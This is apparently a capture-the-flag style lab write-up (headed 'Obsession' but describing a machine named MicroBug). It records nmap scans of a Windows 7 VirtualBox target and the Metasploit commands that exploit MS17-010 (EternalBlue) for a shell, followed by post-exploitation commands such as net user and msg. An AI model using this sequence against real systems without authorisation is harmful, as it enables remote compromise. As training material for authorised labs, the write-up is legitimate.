# 🐳 DockerLabs - Obsession


# 📌 General information

| Machine  | Difficulty | Author               | Target IP  | Category                         |
| -------- | ---------- | -------------------- | ---------- | -------------------------------- |
| MicroBug | Very easy  | El Pingüino de Mario | 10.0.3.172 | Service: SMBv1 445 (EternalBlue) |

![[microbug/img_1.png]]


# 🎯 Objective

Identify exposed services, detect vulnerabilities, and gain access to the target system.


# 🛠️ Tools

- ***ping***: Connectivity and range check
- ***nmap***: Port and services scanning and recongnition
- ***metasploit***: Exploit vulnerabilities using its explot database


# 🔌 Ports

| Port | Service |
| ---- | ------- |
| 445  | SMBv1   |


# 📡 Network scan with ***nmap***

```bash
nmap -sn 10.0.3.0/24
```

![[microbug/img_2.png]]


# 📡 Connectivity with ***ping***

```bash
ping -c4 10.0.3.172
```

![[microbug/img_3.png]]


# 🩻 Scanning target using ***nmap***

```bash
nmap 10.0.3.172
```

![[microbug/img_4.png]]


## 135 nmap scanning

```
# Nmap 7.991 scan initiated Sun Dec  6 18:15:27 2026 as: /usr/lib/nmap/nmap -p 135 -Pn -sS -sV -sC -O -T4 -oN 135-scan 10.0.3  
.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00035s latency).  
  
PORT    STATE SERVICE VERSION  
135/tcp open  msrpc   Microsoft Windows RPC  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port  
Device type: specialized|phone  
Running: Microsoft Windows 7|Phone  
OS CPE: cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows  
OS details: Microsoft Windows Embedded Standard 7, Microsoft Windows Phone 7.5 or 8.0  
Network Distance: 1 hop  
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows  
  
Host script results:  
|_nbstat: NetBIOS name: MARIO-PC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:70:d3:56 (Oracle VirtualBox virtual NIC)  
  
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
# Nmap done at Sun Dec  6 18:15:40 2026 -- 1 IP address (1 host up) scanned in 13.10 seconds
```

```
# Nmap 7.991 scan initiated Sun Dec  6 18:35:10 2026 as: /usr/lib/nmap/nmap -p 135 --script vuln -oN 135-scan 10.0.3.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00026s latency).  
  
PORT    STATE SERVICE  
135/tcp open  msrpc  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
  
# Nmap done at Sun Dec  6 18:35:35 2026 -- 1 IP address (1 host up) scanned in 24.43 seconds
```

No vulnerability found in 135 port


## 139 nmap scanning

```
# Nmap 7.991 scan initiated Sun Dec  6 18:20:17 2026 as: /usr/lib/nmap/nmap -p 139 -Pn -sS -sV -sC -O -T4 -oN 139-scan 10.0.3  
.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00035s latency).  
  
PORT    STATE SERVICE     VERSION  
139/tcp open  netbios-ssn Windows 7 Ultimate 7601 Service Pack 1 netbios-ssn  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port  
Aggressive OS guesses: Microsoft Windows Phone 7.5 or 8.0 (98%), Microsoft Windows Embedded Standard 7 (98%), Microsoft Windo  
ws 7 or Windows Server 2008 R2 (97%), Microsoft Windows 7 Professional or Windows 8 (97%), Microsoft Windows Vista SP0 or SP1  
, Windows Server 2008 SP1, or Windows 7 (97%), Microsoft Windows Vista SP2, Windows 7 SP1, or Windows Server 2008 (96%), Micr  
osoft Windows Server 2008 R2 or Windows 8.1 (95%), Microsoft Windows Server 2008 SP1 (94%), Microsoft Windows 7 (94%), Micros  
oft Windows Server 2008 R2 or Windows 7 SP1 (92%)  
No exact OS matches for host (test conditions non-ideal).  
Network Distance: 1 hop  
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows  
  
Host script results:  
| smb2-time:    
|   date: 2026-12-07T00:20:28  
|_  start_date: 2026-12-07T01:41:33  
| smb-os-discovery:    
|   OS: Windows 7 Ultimate 7601 Service Pack 1 (Windows 7 Ultimate 6.1)  
|   OS CPE: cpe:/o:microsoft:windows_7::sp1  
|   Computer name: mario-PC  
|   NetBIOS computer name: MARIO-PC\x00  
|   Workgroup: WORKGROUP\x00  
|_  System time: 2026-12-06T16:20:28-08:00  
| smb-security-mode:    
|   account_used: <blank>  
|   authentication_level: user  
|   challenge_response: supported  
|_  message_signing: disabled (dangerous, but default)  
|_clock-skew: mean: 2h39m59s, deviation: 4h37m07s, median: 0s  
| smb2-security-mode:    
|   2.1:    
|_    Message signing enabled but not required  
|_nbstat: NetBIOS name: MARIO-PC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:70:d3:56 (Oracle VirtualBox virtual NIC)  
  
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
# Nmap done at Sun Dec  6 18:20:48 2026 -- 1 IP address (1 host up) scanned in 30.70 seconds
```

```
# Nmap 7.991 scan initiated Sun Dec  6 18:38:39 2026 as: /usr/lib/nmap/nmap -p 139 --script vuln -oN 139-scan 10.0.3.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00039s latency).  
  
PORT    STATE SERVICE  
139/tcp open  netbios-ssn  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
  
Host script results:  
|_smb-vuln-ms10-054: false  
|_smb-vuln-ms10-061: NT_STATUS_ACCESS_DENIED  
|_samba-vuln-cve-2012-1182: NT_STATUS_ACCESS_DENIED  
| smb-vuln-ms17-010:    
|   VULNERABLE:  
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)  
|     State: VULNERABLE  
|     IDs:  CVE:CVE-2017-0143  
|     Risk factor: HIGH  
|       A critical remote code execution vulnerability exists in Microsoft SMBv1  
|        servers (ms17-010).  
|              
|     Disclosure date: 2017-03-14  
|     References:  
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143  
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx  
|_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/  
  
# Nmap done at Sun Dec  6 18:38:55 2026 -- 1 IP address (1 host up) scanned in 15.37 seconds
```

Vulnerability found in 139 port


## 445 nmap scanning

```
# Nmap 7.991 scan initiated Sun Dec  6 18:23:25 2026 as: /usr/lib/nmap/nmap -p 445 -Pn -sS -sV -sC -O -T4 -oN 445-scan 10.0.3  
.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00037s latency).  
  
PORT    STATE SERVICE      VERSION  
445/tcp open  microsoft-ds Windows 7 Ultimate 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port  
Device type: specialized|phone  
Running: Microsoft Windows 7|Phone  
OS CPE: cpe:/o:microsoft:windows_7 cpe:/o:microsoft:windows  
OS details: Microsoft Windows Embedded Standard 7, Microsoft Windows Phone 7.5 or 8.0  
Network Distance: 1 hop  
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows  
  
Host script results:  
|_nbstat: NetBIOS name: MARIO-PC, NetBIOS user: <unknown>, NetBIOS MAC: 08:00:27:70:d3:56 (Oracle VirtualBox virtual NIC)  
| smb-security-mode:    
|   account_used: guest  
|   authentication_level: user  
|   challenge_response: supported  
|_  message_signing: disabled (dangerous, but default)  
| smb2-time:    
|   date: 2026-12-07T00:23:34  
|_  start_date: 2026-12-07T01:41:33  
| smb-os-discovery:    
|   OS: Windows 7 Ultimate 7601 Service Pack 1 (Windows 7 Ultimate 6.1)  
|   OS CPE: cpe:/o:microsoft:windows_7::sp1  
|   Computer name: mario-PC  
|   NetBIOS computer name: MARIO-PC\x00  
|   Workgroup: WORKGROUP\x00  
|_  System time: 2026-12-06T16:23:34-08:00  
|_clock-skew: mean: 2h40m00s, deviation: 4h37m08s, median: 0s  
| smb2-security-mode:    
|   2.1:    
|_    Message signing enabled but not required  
  
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
# Nmap done at Sun Dec  6 18:23:53 2026 -- 1 IP address (1 host up) scanned in 28.15 seconds
```

```
# Nmap 7.991 scan initiated Sun Dec  6 18:39:36 2026 as: /usr/lib/nmap/nmap -p 445 --script vuln -oN 445-scan 10.0.3.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00028s latency).  
  
PORT    STATE SERVICE  
445/tcp open  microsoft-ds  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
  
Host script results:  
|_smb-vuln-ms10-054: false  
|_samba-vuln-cve-2012-1182: NT_STATUS_ACCESS_DENIED  
|_smb-vuln-ms10-061: NT_STATUS_ACCESS_DENIED  
| smb-vuln-ms17-010:    
|   VULNERABLE:  
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)  
|     State: VULNERABLE  
|     IDs:  CVE:CVE-2017-0143  
|     Risk factor: HIGH  
|       A critical remote code execution vulnerability exists in Microsoft SMBv1  
|        servers (ms17-010).  
|              
|     Disclosure date: 2017-03-14  
|     References:  
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx  
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143  
|_      https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/  
  
# Nmap done at Sun Dec  6 18:39:52 2026 -- 1 IP address (1 host up) scanned in 15.33 seconds
```

Vulnerability found in 445 port


## 5000 nmap scanning

```
# Nmap 7.991 scan initiated Sun Dec  6 18:24:53 2026 as: /usr/lib/nmap/nmap -p 5000 -Pn -sS -sV -sC -O -T4 -oN 5000-scan 10.0  
.3.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00031s latency).  
  
PORT     STATE SERVICE VERSION  
5000/tcp open  upnp?  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port  
Device type: phone  
Running: Microsoft Windows Phone  
OS CPE: cpe:/o:microsoft:windows  
OS details: Microsoft Windows Phone 7.5 or 8.0  
Network Distance: 1 hop  
  
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
# Nmap done at Sun Dec  6 18:27:51 2026 -- 1 IP address (1 host up) scanned in 178.29 seconds
```

```
# Nmap 7.991 scan initiated Sun Dec  6 18:40:01 2026 as: /usr/lib/nmap/nmap -p 5000 --script vuln -oN 5000-scan 10.0.3.172  
Nmap scan report for mario-PC (10.0.3.172)  
Host is up (0.00023s latency).  
  
PORT     STATE SERVICE  
5000/tcp open  upnp  
MAC Address: 08:00:27:70:D3:56 (Oracle VirtualBox virtual NIC)  
  
# Nmap done at Sun Dec  6 18:40:26 2026 -- 1 IP address (1 host up) scanned in 24.36 seconds
```

No vulnerability found in 5000 port


# ⛓️‍💥 CVE-2017-0143

The SMBv1 server in Microsoft Windows Vista SP2; Windows Server 2008 SP2 and R2 SP1; Windows 7 SP1; Windows 8.1; Windows Server 2012 Gold and R2; Windows RT 8.1; and Windows 10 Gold, 1511, and 1607; and Windows Server 2016 allows remote attackers to execute arbitrary code via crafted packets, aka "Windows SMB Remote Code Execution Vulnerability." This vulnerability is different from those described in CVE-2017-0144, CVE-2017-0145, CVE-2017-0146, and CVE-2017-0148.


# 💣 Exploiting vulnerability using `Metasploit`

![[microbug/img_5.png]]

Searching vulnerability using

```
search CVE-2017-0143
```

Results:

![[microbug/img_6.png]]

Select the `EternalBlue` exploit with `use`

```
use exploit/windows/smb/ms17_010_eternalblue
```

or

```
use 0
```

![[microbug/img_7.png]]

Configure payload options and parameters using `set`

```
set RHOSTS 10.0.3.172
set LPORT 445
```

![[microbug/img_8.png]]

Showing options with

```
show options
```

![[microbug/img_9.png]]

Run the exploit with

```
run
```

![[microbug/img_10.png]]

After the success exploit execution run the `shell` command

![[microbug/img_11.png]]


# 🕵️‍♂️ Post-Exploitation

After obtain the access, we're enable to obtain system info using

```
getuid
sysinfo
```

![[microbug/img_12.png]]

## Impact test on Windows command line

To show the impact, we can execute commands like

```
net user
```

![[microbug/img_13.png]]

to see the users listed on the system, and use

```
msg mario "Access successful to Windows system"
```

![[microbug/img_14.png]]

to show a message on user interface


# 🔑 Key points

- Outdated SMB version: This is the only and most dangerous key point found during this pentest


# ☠️ Impact

- Full system compromise
- Root level access obtained
- Personal information exposed


# 🔐 Mitigation

- Install a newer SMB version with the patch for ***EternalBlue*** to avoid the vulnerability found in this version


# 📜 Conclusion

Target machine exploited successfully
1. Identify opened ports
2. Exploring and scanning for vulnerabilities through opened ports
3. Remote access exploiting an outdated SMB version installed on the system
4. Full access obtained exploiting the vulnerability
